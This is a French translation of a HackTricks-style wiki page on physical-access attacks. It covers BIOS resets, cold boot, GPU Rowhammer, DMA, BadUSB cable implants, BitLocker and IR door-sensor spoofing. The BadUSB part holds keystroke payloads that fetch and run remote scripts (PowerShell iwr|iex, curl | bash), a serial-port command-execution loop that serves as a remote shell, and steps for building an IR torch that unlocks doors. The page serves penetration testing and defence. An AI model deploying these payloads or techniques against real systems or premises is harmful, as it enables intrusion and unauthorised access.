# <span class="translation-source-anchor" id="physical-attacks"></span>Attaques physiques

{{#include ../banners/hacktricks-training.md}}

Pour la découverte d’interfaces au niveau de la carte, les consoles série, l’accès à la mémoire flash, les canaux auxiliaires et le glitching, consultez [Le piratage matériel](hardware-hacking/README.md) et ses chapitres consacrés à chaque interface. Cette page couvre les attaques nécessitant un accès physique à l’ensemble du système.

## <span class="translation-source-anchor" id="bios-password-recovery-and-system-security"></span>Récupération du mot de passe BIOS et sécurité du système

Les paramètres du micrologiciel des anciens PC peuvent être réinitialisés en débranchant la pile CMOS ou en utilisant un cavalier d’effacement du CMOS documenté. La durée nécessaire hors tension dépend de la carte, et les mots de passe ou clés UEFI modernes peuvent être stockés dans une mémoire flash non volatile, un contrôleur embarqué ou un dispositif de sécurité, et donc survivre au retrait de la pile. Consultez le manuel de la carte ou de maintenance avant de court-circuiter des broches ; cette procédure peut également invalider les mesures TPM et déclencher la récupération du chiffrement du disque.

Sur les anciens systèmes x86, des outils tels que **killCMOS** et **CmosPwd** peuvent examiner ou modifier les paramètres enregistrés dans le CMOS depuis un environnement amorçable. CmosPwd reconnaît les formats de mot de passe d’un ensemble documenté d’anciennes familles de BIOS et peut sauvegarder, restaurer ou effacer/supprimer l’état du CMOS ; ses versions publiées ciblent les environnements DOS/Windows anciens, Linux, FreeBSD, et NetBSD.<sup>[[18]](#references)</sup> Ces utilitaires ne suppriment pas les mots de passe UEFI de façon générique et nécessitent un accès suffisant au matériel et au micrologiciel.

Certains micrologiciels d’ordinateurs portables affichent un code de défi propre au fabricant après plusieurs tentatives de mot de passe infructueuses. Des bases de données telles que [bios-pw.org](https://bios-pw.org) peuvent dériver des mots de passe de récupération des anciens fabricants pour certains modèles, mais de nombreux systèmes verrouillent l’accès sans proposer de défi permettant de les dériver. Considérez tout mot de passe généré comme propre au modèle et évitez d’épuiser les compteurs de tentatives irréversibles.

### <span class="translation-source-anchor" id="uefi-security"></span>Sécurité UEFI

Pour les systèmes **UEFI** modernes, CHIPSEC peut auditer les protections des variables Secure Boot. Commencez par la vérification non modificatrice ci-dessous ; le mode facultatif `-a modify` tente délibérément d’altérer les variables et ne doit être utilisé que sur un système de laboratoire pouvant être récupéré. CHIPSEC avertit lui-même que son pilote à privilèges et son accès matériel de bas niveau ne conviennent pas aux terminaux de production.<sup>[[11]](#references)</sup>

```bash
chipsec_main -m common.secureboot.variables
# Destructive validation on a recoverable test system only:
chipsec_main -m common.secureboot.variables -a modify
```

---

## <span class="translation-source-anchor" id="ram-analysis-and-cold-boot-attacks"></span>Analyse de la RAM et attaques par démarrage à froid

La DRAM ne perd pas immédiatement chaque bit lorsque le rafraîchissement s’arrête. La vitesse de dégradation varie considérablement selon la technologie des modules et la température ; le refroidissement peut préserver des données exploitables bien plus longtemps qu’un cycle d’alimentation sans refroidissement. Une attaque par démarrage à froid redémarre rapidement le système dans un environnement d’acquisition minimal, ou transfère un module refroidi, capture la mémoire brute et reconstitue les clés cryptographiques malgré la dégradation des bits. Un utilitaire de copie de disque n’est pas automatiquement un outil d’acquisition de la mémoire physique, et Volatility analyse une capture au lieu de l’effectuer ; utilisez un outil d’acquisition validé et adapté à la plateforme.<sup>[[12]](#references)</sup>

---

## <span class="translation-source-anchor" id="gpu-rowhammer-against-page-tables"></span>Rowhammer GPU contre les tables de pages

Les attaques Rowhammer modernes contre les GPU sont beaucoup plus efficaces lorsqu’elles ciblent les **métadonnées de mémoire virtuelle du GPU** plutôt que des tampons ordinaires. Des travaux récents sur les **GPU NVIDIA Ampere à mémoire GDDR6** montrent qu’un attaquant exécutant du code CUDA sans privilèges peut créer des motifs de martèlement propres au GPU, utiliser le **conditionnement de la mémoire** pour placer les structures de pagination dans des lignes vulnérables, puis inverser des bits dans la **table de pages de dernier niveau** ou dans un **répertoire de pages** intermédiaire. Dès qu’une seule entrée de traduction est corrompue, l’attaquant peut amorcer une **lecture/écriture arbitraire de la mémoire GPU** , puis pivoter vers une compromission de l’hôte.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="exploitation-pattern"></span>Schéma d’exploitation

1. **Repérer les lignes susceptibles d’être martelées** dans la GDDR6 et créer des séquences de martèlement tenant compte du rafraîchissement et non uniformes, qui contournent les atténuations intégrées à la DRAM.
2. **Manipuler les allocations GPU** afin que le pilote place les structures de traduction des pages à des emplacements physiques susceptibles d’être martelés, plutôt que de les maintenir dans le pool protégé par défaut. En pratique, cela peut consister à épuiser la région de mémoire basse utilisée pour les tables de pages et à disperser de grands mappages UVM clairsemés avec des pas contrôlés.
3. **Corrompre les métadonnées de traduction** , telles que le **PFN** ou les bits liés à l’aperture dans une entrée de table ou de répertoire de pages, afin que la page virtuelle contrôlée par l’attaquant pointe vers des pages de tables de pages, de la mémoire GPU arbitraire ou des mappages système visibles par l’hôte.
4. Réutiliser le mappage falsifié pour réécrire d’autres entrées de traduction et obtenir une **lecture/écriture arbitraire de la mémoire GPU** dans différents contextes GPU.

### <span class="translation-source-anchor" id="host-pivot-and-mitigations"></span>Pivot vers l’hôte et mesures d’atténuation

- Lorsque l’**IOMMU est désactivée**, les mappages falsifiés de l’aperture système peuvent exposer au GPU n’importe quelle **mémoire physique de l’hôte** , transformant la primitive GPU en compromission complète de l’hôte.<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>
- **GDDRHammer** cible les entrées de table de pages de dernier niveau, tandis que **GeForge** montre qu’il peut être plus facile de corrompre un niveau du répertoire de pages, car un seul bit inversé peut réorienter un sous-arbre de traduction plus vaste. Ne considérez pas une seule couche de pagination comme étant la seule critique pour la sécurité.<sup>[[1]](#references)[[2]](#references)</sup>
- L’**IOMMU** reste importante, car elle bloque le chemin direct vers la mémoire arbitraire de l’hôte utilisé par GDDRHammer/GeForge, mais elle ne constitue **pas une mesure d’atténuation complète**. **GPUBreach** montre un pivot de deuxième étape où l’attaquant corrompt des tampons CPU modifiables par le GPU et appartenant au pilote, puis déclenche des bogues de sécurité mémoire du pilote NVIDIA pour obtenir une primitive d’écriture dans le noyau et un **shell root** , même lorsque l’IOMMU est activée.<sup>[[3]](#references)</sup>
- L’**ECC au niveau système** est une mesure de renforcement pratique sur les GPU de station de travail et de serveur compatibles. Les GPU grand public sans ECC offrent une protection plus faible.<sup>[[4]](#references)</sup>
- Ces attaques ne sont pas purement théoriques : **GeForge** a signalé **1 171** inversions de bits sur une RTX 3060 et **202** sur une RTX A6000, ce qui a suffi à établir une chaîne fonctionnelle d’élévation de privilèges sur l’hôte.<sup>[[2]](#references)[[9]](#references)</sup>

---

## <span class="translation-source-anchor" id="direct-memory-access-dma-attacks"></span>Attaques par accès direct à la mémoire (DMA)

Pour le correctif hors ligne d’IFR UEFI/NVRAM permettant d’abaisser le niveau d’application de l’IOMMU avant le démarrage et d’activer une chaîne d’attaque DMA sous Windows, voir :

{{#ref}}
firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

**Inception** démontre l’**acquisition et la modification de mémoire par DMA** via des interfaces comme FireWire et les premières configurations Thunderbolt, notamment au moyen de signatures historiques de contournement de l’écran de connexion. Il ne s’agit pas simplement d’une méthode « inefficace contre Windows 10 » : la possibilité d’exploiter dépend de l’interface, de la version cible, de la stratégie IOMMU, de l’état du verrouillage et de la prise en charge et de l’activation de la protection DMA du noyau Windows. Windows 10 version 1803 et ultérieure a introduit la protection DMA du noyau sur les plateformes compatibles, modifiant considérablement la surface d’attaque.<sup>[[13]](#references)[[14]](#references)</sup>

---

## <span class="translation-source-anchor" id="live-cdusb-for-system-access"></span>Accès au système via un CD/USB autonome

Sur un volume Windows non chiffré ou déjà déverrouillé, un environnement hors ligne peut remplacer des fichiers binaires d’accessibilité tels que **sethc.exe** ou **Utilman.exe** par **cmd.exe**, donnant accès à une invite de commandes SYSTEM lorsque le raccourci correspondant de l’écran de connexion est utilisé. Des outils comme **chntpw** peuvent modifier les données de comptes locaux SAM. Ces méthodes ne contournent pas un volume BitLocker verrouillé et peuvent endommager les identifiants protégés par DPAPI/EFS ; conservez des copies forensiques et des sauvegardes.

**Kon-Boot** est un outil commercial de contournement de l’authentification au démarrage, destiné aux configurations Windows/macOS prises en charge. La compatibilité dépend du système d’exploitation, du mode du micrologiciel, de Secure Boot et de la configuration du chiffrement du disque ; l’outil ne déchiffre pas un volume verrouillé par BitLocker.<sup>[[10]](#references)</sup>

---

## <span class="translation-source-anchor" id="handling-windows-security-features"></span>Gestion des fonctionnalités de sécurité de Windows

### <span class="translation-source-anchor" id="boot-and-recovery-shortcuts"></span>Raccourcis de démarrage et de récupération

- **Suppr**, F2, F10 ou une autre touche propre au fabricant peut ouvrir la configuration du micrologiciel.
- **F8** donne accès aux options de démarrage avancées de l’ancien Windows uniquement sur les configurations où cette méthode est encore activée ; l’accès à la récupération varie selon les versions actuelles.
- Maintenir la touche **Maj** peut empêcher l’ouverture de session automatique de Windows dans certaines configurations, bien que les paramètres de stratégie ou du Registre puissent désactiver ce comportement.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="bad-usb-devices"></span>Périphériques USB malveillants

Des périphériques tels que **USB Rubber Ducky** et les cartes Teensy peuvent être reconnus comme des claviers HID de confiance et injecter des frappes prédéfinies. La charge utile dispose initialement des privilèges et de l’accès au bureau de la session ouverte ; les invites UAC, le verrouillage de l’écran, la disposition du clavier, le minutage et la stratégie USB du point de terminaison restent néanmoins des contraintes.<sup>[[15]](#references)</sup>

Les périphériques programmables peuvent également attaquer les analyseurs du noyau hôte et coordonner plusieurs périphériques USB pour préparer le tas et divulguer des informations :

{{#ref}}
../binary-exploitation/linux-kernel-exploitation/usb-audio-descriptor-oob-kaslr-leak.md
{{#endref}}

Pour un cas concernant l’analyseur de stockage de masse UAS de Windows, voir :

{{#ref}}
../binary-exploitation/windows-kernel-exploitation/uasp-report-luns-cache-size-oob-write.md
{{#endref}}

### <span class="translation-source-anchor" id="volume-shadow-copy"></span>Cliché instantané de volume

Les privilèges d’administrateur ou de sauvegarde permettent de créer une copie instantanée ou d’enregistrer des ruches du Registre afin de récupérer des fichiers verrouillés tels que **SAM** et **SYSTEM** . Il s’agit d’une technique de collecte après compromission, et non d’un contournement des privilèges ; elle doit être corrélée aux événements `diskshadow`/VSS et d’exportation de ruches du Registre.

## <span class="translation-source-anchor" id="badusb--hid-implant-techniques"></span>Techniques d’implantation BadUSB / HID

### <span class="translation-source-anchor" id="nfc-triggered-android-hid-gadget"></span>Gadget HID Android déclenché par NFC

Un téléphone Android rooté peut devenir un clavier USB programmable uniquement si son contrôleur USB et son noyau prennent en charge les **gadgets USB/HID**. Sur les appareils compatibles, Kali NetHunter expose des profils de gadget par l’intermédiaire de **USB Arsenal**. Une autre option est [USB Gadget Tool](https://github.com/tejado/android-usb-gadget), qui crée des fonctions de gadget ConfigFS et peut exposer des périphériques caractères de clavier/souris tels que `/dev/hidg0` et `/dev/hidg1`. L’outil crée uniquement le point de terminaison du gadget ; un processus distinct doit lui écrire des rapports HID. L’accès root ne peut pas compenser un noyau dépourvu de ConfigFS, de prise en charge des gadgets HID ou d’un contrôleur de périphérique USB utilisable.<sup>[[19]](#references)[[20]](#references)[[21]](#references)</sup>

Ce point de terminaison peut être associé au NFC Android comme déclencheur physique. L’application [NFC-to-HID](https://github.com/androidmalware/NFC-to-HID) lit l’UID d’une étiquette, le convertit dans la représentation attendue, vérifie une liste d’autorisation locale et envoie une séquence de clavier configurée de type Rubber Ducky en cas de correspondance. L’hôte connecté voit une saisie clavier ordinaire et n’a besoin d’aucun logiciel NFC.<sup>[[22]](#references)[[24]](#references)</sup>

Vérifiez la détection et la disposition du clavier dans un éditeur de texte vierge avant d’utiliser des raccourcis ou des commandes. Voici une charge utile inoffensive :<sup>[[24]](#references)</sup>

```text
DELAY 1000
STRING NFC HID test successful
ENTER
```

Limites de confiance importantes :<sup>[[22]](#references)[[23]](#references)[[24]](#references)</sup>

- Une **liste d’autorisation d’UID sert à l’identification, pas à l’authentification**. Les UID sont publics et certains types de jetons ou émulateurs permettent le clonage ou l’usurpation d’identité. Une copie d’un UID autorisé suit le même chemin de traitement que le jeton d’origine.
- Le module Magisk **NfcScreenOff** modifie le service NFC pour qu’il se comporte comme si l’écran était allumé et déverrouillé. Si le téléphone est déjà connecté à un hôte, cela peut permettre à quelqu’un de déclencher la charge utile sans déverrouiller le téléphone.
- Les mots de passe, les jetons d’API et les commandes stockés dans la charge utile sont des secrets récupérables sur un appareil rooté ou dont le chargeur de démarrage est déverrouillé. Saisir un mot de passe via HID relève de l’automatisation avec mot de passe réutilisable, et non de l’authentification sans mot de passe.
- L’injection HID agit avec les privilèges du bureau actif et dépend du focus, du timing et de la disposition du clavier de l’hôte. Exigez une confirmation récente de l’utilisateur avant de lancer des actions sensibles, évitez d’inclure des secrets privilégiés dans les scripts et utilisez un authentificateur cryptographique à défi-réponse pour une véritable authentification.

### <span class="translation-source-anchor" id="wi-fi-managed-cable-implants"></span>Implants câblés gérés par Wi-Fi

- Les implants basés sur ESP32-S3, tels que **Evil Crow Cable Wind** , se dissimulent dans des câbles USB-A→USB-C ou USB-C↔USB-C, se présentent uniquement comme un clavier USB et exposent leur pile C2 via Wi-Fi. L’opérateur doit seulement alimenter le câble depuis l’hôte de la victime, créer un point d’accès nommé `Evil Crow Cable Wind` avec le mot de passe `123456789`, et accéder à [http://cable-wind.local/](http://cable-wind.local/) (ou à son adresse DHCP) pour atteindre l’interface HTTP intégrée.<sup>[[8]](#references)</sup>
- L’interface Web comporte des onglets pour *Éditeur de charges utiles*, *Téléverser une charge utile*, *Liste des charges utiles*, *Exécution automatique*, *Shell distant* et *Configuration*. Les charges utiles stockées sont étiquetées par système d’exploitation, les dispositions de clavier peuvent être changées à la volée et les chaînes VID/PID peuvent être modifiées pour imiter des périphériques connus.
- Comme le C2 se trouve dans le câble, un téléphone peut préparer des charges utiles, déclencher leur exécution et gérer les identifiants Wi-Fi sans passer par le réseau de l’organisation — pratique pour les intrusions physiques de courte durée.

### <span class="translation-source-anchor" id="os-aware-autoexec-payloads"></span>Charges utiles AutoExec tenant compte du système d’exploitation

- Les règles AutoExec associent une ou plusieurs charges utiles à exécuter dès l’énumération USB. L’implant effectue une identification sommaire du système d’exploitation et sélectionne le script correspondant.
- Exemple de procédure :
  - *Windows :* `GUI r` → `powershell.exe` → `STRING powershell -nop -w hidden -c "iwr http://10.0.0.1/drop.ps1|iex"` → `ENTER`.
  - *macOS/Linux :* `COMMAND SPACE` (Spotlight) ou `CTRL ALT T` (terminal) → `STRING curl -fsSL http://10.0.0.1/init.sh | bash` → `ENTER`.
- Comme l’exécution ne nécessite aucune intervention, le simple remplacement d’un câble de recharge peut permettre un accès initial par « plug-and-pwn » dans le contexte de l’utilisateur connecté.

### <span class="translation-source-anchor" id="hid-bootstrapped-remote-shell-over-wi-fi-tcp"></span>Shell distant amorcé par HID via TCP sur Wi-Fi

1. **Amorçage par frappes clavier :** Une charge utile stockée ouvre une console et y colle une boucle qui exécute tout ce qui arrive sur le nouveau périphérique série USB. Voici une variante Windows minimale :

```powershell
$port=New-Object System.IO.Ports.SerialPort 'COM6',115200,'None',8,'One'
$port.Open(); while($true){$cmd=$port.ReadLine(); if($cmd){Invoke-Expression $cmd}}
```

2. **Relais par câble :** L’implant maintient ouvert le canal USB CDC tandis que son ESP32-S3 lance un client TCP (script Python, APK Android ou exécutable de bureau) vers l’opérateur. Tous les octets saisis dans la session TCP sont transmis à la boucle série ci-dessus, permettant l’exécution de commandes à distance même sur des hôtes isolés. La sortie est limitée ; les opérateurs exécutent donc généralement des commandes à l’aveugle (création de comptes, préparation d’outils supplémentaires, etc.).

### <span class="translation-source-anchor" id="http-ota-update-surface"></span>Surface d’attaque de mise à jour OTA via HTTP

- L’interface documentée d’Evil Crow Cable Wind expose un point de terminaison de mise à jour du micrologiciel sans authentification à `/update` :<sup>[[8]](#references)</sup>

```bash
curl -F "file=@firmware.ino.bin" http://cable-wind.local/update
```

- Sur le terrain, les opérateurs peuvent remplacer à chaud des fonctionnalités (par exemple, installer le micrologiciel USB Army Knife) en cours d’opération, sans ouvrir le câble. L’implant peut ainsi passer à de nouvelles capacités tout en restant branché à l’hôte ciblé.

## <span class="translation-source-anchor" id="bypassing-bitlocker-encryption"></span>Contourner le chiffrement BitLocker

Une acquisition forensique autorisée d’un système en fonctionnement ou récemment utilisé peut contenir une clé maître de volume BitLocker ou du matériel cryptographique associé lorsque le volume est déverrouillé. Des outils commerciaux tels qu’Elcomsoft Forensic Disk Decryptor et Passware Kit Forensic peuvent rechercher dans des images mémoire prises en charge, des fichiers d’hibernation ou des vidages sur incident, mais la réussite n’est pas garantie. Les versions modernes de Windows chiffrent également les vidages sur incident lorsque BitLocker est activé, et un mot de passe de récupération stocké de 48 chiffres est un artefact différent d’une clé de volume en mémoire.<sup>[[12]](#references)[[16]](#references)</sup>

---

## <span class="translation-source-anchor" id="social-engineering-for-recovery-key-addition"></span>Ingénierie sociale pour l’ajout d’une clé de récupération

Un attaquant qui persuade un administrateur d’exécuter des commandes de gestion de BitLocker peut ajouter un protecteur par mot de passe de récupération, clé externe ou autre, puis le capturer. Un mot de passe de récupération ne peut pas être une chaîne arbitraire de zéros : les mots de passe de récupération numériques BitLocker doivent respecter un format validé de 48 chiffres. La syntaxe d’administration autorisée pertinente est `manage-bde -protectors -add C: -recoverypassword` ; répertoriez les protecteurs obtenus avec `manage-bde -protectors -get C:`. Surveillez l’ajout de protecteurs et veillez à ce que les nouveaux éléments de récupération soient conservés uniquement dans des emplacements approuvés.<sup>[[16]](#references)</sup>

---

## <span class="translation-source-anchor" id="exploiting-chassis-intrusion--maintenance-switches-to-factory-reset-the-bios"></span>Exploiter les interrupteurs d’intrusion du châssis/de maintenance pour réinitialiser le BIOS aux paramètres d’usine

De nombreux ordinateurs portables modernes et ordinateurs de bureau compacts sont équipés d’un **interrupteur d’intrusion du châssis** , surveillé par le contrôleur embarqué (EC) et le micrologiciel BIOS/UEFI.  Bien que cet interrupteur serve principalement à déclencher une alerte lorsqu’un appareil est ouvert, certains fabricants implémentent parfois un **raccourci de récupération non documenté** , activé lorsque l’interrupteur est actionné selon une séquence précise.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="how-the-attack-works"></span>Fonctionnement de l’attaque

1. L’interrupteur est relié à une **interruption GPIO** de l’EC.
2. Le micrologiciel exécuté par l’EC suit le **calendrier et le nombre d’appuis**.
3. Lorsqu’une séquence codée en dur est reconnue, l’EC appelle une routine de *réinitialisation de la carte mère* qui **efface le contenu de la NVRAM/CMOS du système**.
4. Au démarrage suivant, les modèles concernés chargent un état réinitialisé du micrologiciel. Selon le fabricant et la révision, l’état effacé peut inclure un mot de passe superviseur, des paramètres de démarrage personnalisés ou des clés Secure Boot enregistrées ; l’état du TPM et les conséquences sur le chiffrement du disque doivent être évalués séparément.

> Une réinitialisation du micrologiciel peut rétablir les options de démarrage externe, mais elle ne **décrypte pas** le stockage. BitLocker ou un autre système de chiffrement intégral du disque peut demander une récupération après des modifications du TPM ou du micrologiciel, tout en continuant de protéger le disque interne sans clé de récupération.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="real-world-example--framework-13-laptop"></span>Exemple concret – ordinateur portable Framework 13

Le raccourci de récupération du Framework 13 (11e/12e/13e génération) est le suivant :

```text
Press intrusion switch  →  hold 2 s
Release                 →  wait 2 s
(repeat the press/release cycle 10× while the machine is powered)
```

Après le dixième cycle, l’EC définit un indicateur qui ordonne au BIOS d’effacer la NVRAM au prochain redémarrage.  Toute la procédure dure environ 40 s et ne nécessite **rien d’autre qu’un tournevis**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="generic-exploitation-procedure"></span>Procédure d’exploitation générique

1. Mettez la cible sous tension ou sortez-la de veille pour que l’EC soit actif.
2. Retirez le capot inférieur pour accéder à l’interrupteur d’intrusion/de maintenance.
3. Reproduisez le schéma de bascule propre au fabricant (consultez la documentation et les forums, ou procédez à une rétro-ingénierie du micrologiciel de l’EC).
4. Remontez l’appareil et redémarrez-le, puis vérifiez quels paramètres du micrologiciel et identifiants ont réellement changé.
5. Si vous y êtes autorisé et que le démarrage externe est disponible, démarrez sur une image live maîtrisée. Une fois qu’un volume interne est légitimement déverrouillé (ou s’il n’a jamais été chiffré), l’environnement live peut récupérer des identifiants et des données, ou inspecter la partition système EFI. La modification de cette partition pour y installer un implant EFI est persistante et très intrusive, et reste limitée par Secure Boot, le démarrage mesuré, la protection en écriture du micrologiciel et la surveillance des terminaux. Les supports de stockage chiffrés restent inaccessibles sans leur clé ou leurs éléments de récupération.

### <span class="translation-source-anchor" id="detection--mitigation"></span>Détection et atténuation

* Consignez les événements d’intrusion dans le châssis dans la console de gestion du système d’exploitation et mettez-les en corrélation avec les réinitialisations inattendues du BIOS.
* Utilisez des **scellés inviolables** sur les vis et les capots pour détecter toute ouverture.
* Conservez les appareils dans des **zones physiquement contrôlées** ; considérez que tout accès physique équivaut à une compromission totale.
* Lorsque cette option est disponible, désactivez la fonction « réinitialisation par commutateur de maintenance » du fabricant ou exigez une autorisation cryptographique supplémentaire pour les réinitialisations de la NVRAM.

---

## <span class="translation-source-anchor" id="covert-ir-injection-against-no-touch-exit-sensors"></span>Injection IR furtive contre les capteurs de sortie sans contact

### <span class="translation-source-anchor" id="sensor-characteristics"></span>Caractéristiques des capteurs
- Les capteurs « wave-to-exit » grand public associent un émetteur LED proche infrarouge à un module récepteur de type télécommande TV, qui ne signale un niveau logique haut qu’après avoir détecté plusieurs impulsions (~4–10) à la porteuse adéquate (≈30 kHz).<sup>[[7]](#references)</sup>
- Un carénage en plastique empêche l’émetteur et le récepteur de se faire face directement. Le contrôleur suppose donc que toute porteuse validée provient d’une réflexion à proximité et actionne un relais qui déverrouille la gâche de la porte.
- Une fois que le contrôleur détecte la présence d’une cible, il modifie souvent l’enveloppe de modulation émise, mais le récepteur continue d’accepter toute salve correspondant à la porteuse filtrée.

### <span class="translation-source-anchor" id="attack-workflow"></span>Procédure d’attaque
1. **Capturer le profil d’émission** – raccordez un analyseur logique aux broches du contrôleur afin d’enregistrer les formes d’onde avant et après détection qui commandent la LED IR interne.
2. **Ne rejouer que la forme d’onde « post-détection »** – retirez l’émetteur d’origine ou ignorez-le, et commandez une LED IR externe avec le motif déjà déclenché dès le départ. Comme le récepteur ne tient compte que du nombre d’impulsions et de leur fréquence, il traite la porteuse usurpée comme une véritable réflexion et active la ligne du relais.
3. **Cadencer la transmission** – émettez la porteuse en salves calibrées (par exemple, quelques dizaines de millisecondes en émission, puis une durée similaire sans émission) afin d’atteindre le nombre minimal d’impulsions sans saturer le contrôle automatique de gain du récepteur ni sa logique de gestion des interférences. Une émission continue désensibilise rapidement le capteur et empêche le relais de s’activer.

### <span class="translation-source-anchor" id="long-range-reflective-injection"></span>Injection réfléchie à longue portée
- Le remplacement de la LED de banc d’essai par une diode IR haute puissance, un pilote MOSFET et des optiques de focalisation permet un déclenchement fiable à ~6 m.
- L’attaquant n’a pas besoin d’être en visibilité directe de l’ouverture du récepteur ; diriger le faisceau vers des murs intérieurs, des étagères ou des encadrements de porte visibles à travers une vitre permet à l’énergie réfléchie de pénétrer dans le champ de vision d’environ 30° et d’imiter un geste de la main à courte portée.
- Comme les récepteurs sont conçus pour détecter uniquement de faibles réflexions, un faisceau externe beaucoup plus puissant peut rebondir sur plusieurs surfaces tout en restant au-dessus du seuil de détection.

### <span class="translation-source-anchor" id="weaponised-attack-torch"></span>Torche d’attaque militarisée
- Intégrer le pilote à l’intérieur d’une lampe de poche commerciale dissimule l’outil à la vue de tous. Remplacez la LED visible par une LED IR haute puissance adaptée à la bande du récepteur, ajoutez un ATtiny412 (ou équivalent) pour générer des salves d’environ 30 kHz, et utilisez un MOSFET pour absorber le courant de la LED.
- Une lentille zoom télescopique concentre le faisceau pour améliorer la portée et la précision, tandis qu’un moteur vibrant commandé par le microcontrôleur confirme par retour haptique que la modulation est active, sans émettre de lumière visible.
- Le passage en revue de plusieurs motifs de modulation enregistrés (fréquences porteuses et enveloppes légèrement différentes) accroît la compatibilité avec les familles de capteurs rebaptisées, permettant à l’opérateur de balayer les surfaces réfléchissantes jusqu’à ce que le relais émette un clic audible et que la porte s’ouvre.

---

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [GDDRHammer : perturber fortement les rangées DRAM — attaques Rowhammer inter-composants depuis les GPU modernes](https://gddr.fail/files/gddrhammer.pdf)
- [2] [GeForge : marteler la mémoire GDDR pour falsifier les tables de pages du GPU, pour le plaisir et le profit](https://stefan1wan.github.io/files/GeForge.pdf)
- [3] [GPUBreach : attaques d’élévation de privilèges sur les GPU à l’aide de Rowhammer](https://gururaj-s.github.io/assets/pdf/SP26_GPUBreach.pdf)
- [4] [NVIDIA - Avis de sécurité : Rowhammer - juillet 2025](https://nvidia.custhelp.com/app/answers/detail/a_id/5671/~/security-notice%3A-rowhammer---july-2025)
- [5] [Pentest Partners – « Framework 13. Appuyez ici pour pwner »](https://www.pentestpartners.com/security-blog/framework-13-press-here-to-pwn/)
- [6] [FrameWiki – Guide de réinitialisation de la carte mère](https://framewiki.net/guides/mainboard-reset)
- [7] [SensePost – « Noooooooo Touch! – Contourner les capteurs de sortie infrarouges sans contact avec une torche IR furtive »](https://sensepost.com/blog/2025/noooooooooo-touch/)
- [8] [Mobile-Hacker – « Branchez, jouez, pwn : piratage avec Evil Crow Cable Wind »](https://www.mobile-hacker.com/2025/12/01/plug-play-pwn-hacking-with-evil-crow-cable-wind/)
- [9] [Bruce Schneier - Attaque Rowhammer contre les puces NVIDIA](https://www.schneier.com/blog/archives/2026/05/rowhammer-attack-against-nvidia-chips.html)
- [10] [Documentation officielle de Kon-Boot et informations de compatibilité](https://kon-boot.com/)
- [11] [Documentation CHIPSEC - Protections des variables de démarrage sécurisé](https://chipsec.github.io/modules/chipsec.modules.common.secureboot.variables.html)
- [12] [N’oublions pas : attaques par démarrage à froid contre les clés de chiffrement](https://www.usenix.org/legacy/events/sec08/tech/full_papers/halderman/halderman.pdf)
- [13] [Inception - Manipulation de la mémoire physique via DMA](https://github.com/carmaa/inception)
- [14] [Microsoft Learn - Protection DMA du noyau](https://learn.microsoft.com/en-us/windows/security/hardware-security/kernel-dma-protection-for-thunderbolt)
- [15] [Documentation du USB Rubber Ducky de Hak5](https://docs.hak5.org/hak5-usb-rubber-ducky/)
- [16] [Microsoft Learn - Guide des opérations BitLocker](https://learn.microsoft.com/en-us/windows/security/operating-system-security/data-protection/bitlocker/operations-guide)
- [17] [Microsoft Learn - Maintenir la touche Maj enfoncée et comportement de l’ouverture de session automatique](https://learn.microsoft.com/en-us/troubleshoot/windows-client/user-profiles-and-logon/hold-shift-key-shutting-down-not-disable-automatic-logon)
- [18] [CGSecurity - Documentation et téléchargements de CmosPwd](https://www.cgsecurity.org/wiki/CmosPwd)
- [19] [Documentation de Kali Linux - USB-Arsenal de NetHunter](https://www.kali.org/docs/nethunter/nethunter-usbarsenal/)
- [20] [Documentation du noyau Linux - Pilote gadget USB HID](https://docs.kernel.org/usb/gadget_hid.html)
- [21] [Outil gadget USB](https://github.com/tejado/android-usb-gadget)
- [22] [NFC vers HID](https://github.com/androidmalware/NFC-to-HID)
- [23] [NfcScreenOff](https://github.com/Jon8RFC/NfcScreenOff)
- [24] [Transformer un téléphone Android rooté en authentificateur NFC et outil d’automatisation pour votre PC](https://mobile-hacker.com/2026/09/21/turn-a-rooted-android-phone-into-an-nfc-authenticator-and-automation-tool-for-your-pc/)

{{#include ../banners/hacktricks-training.md}}
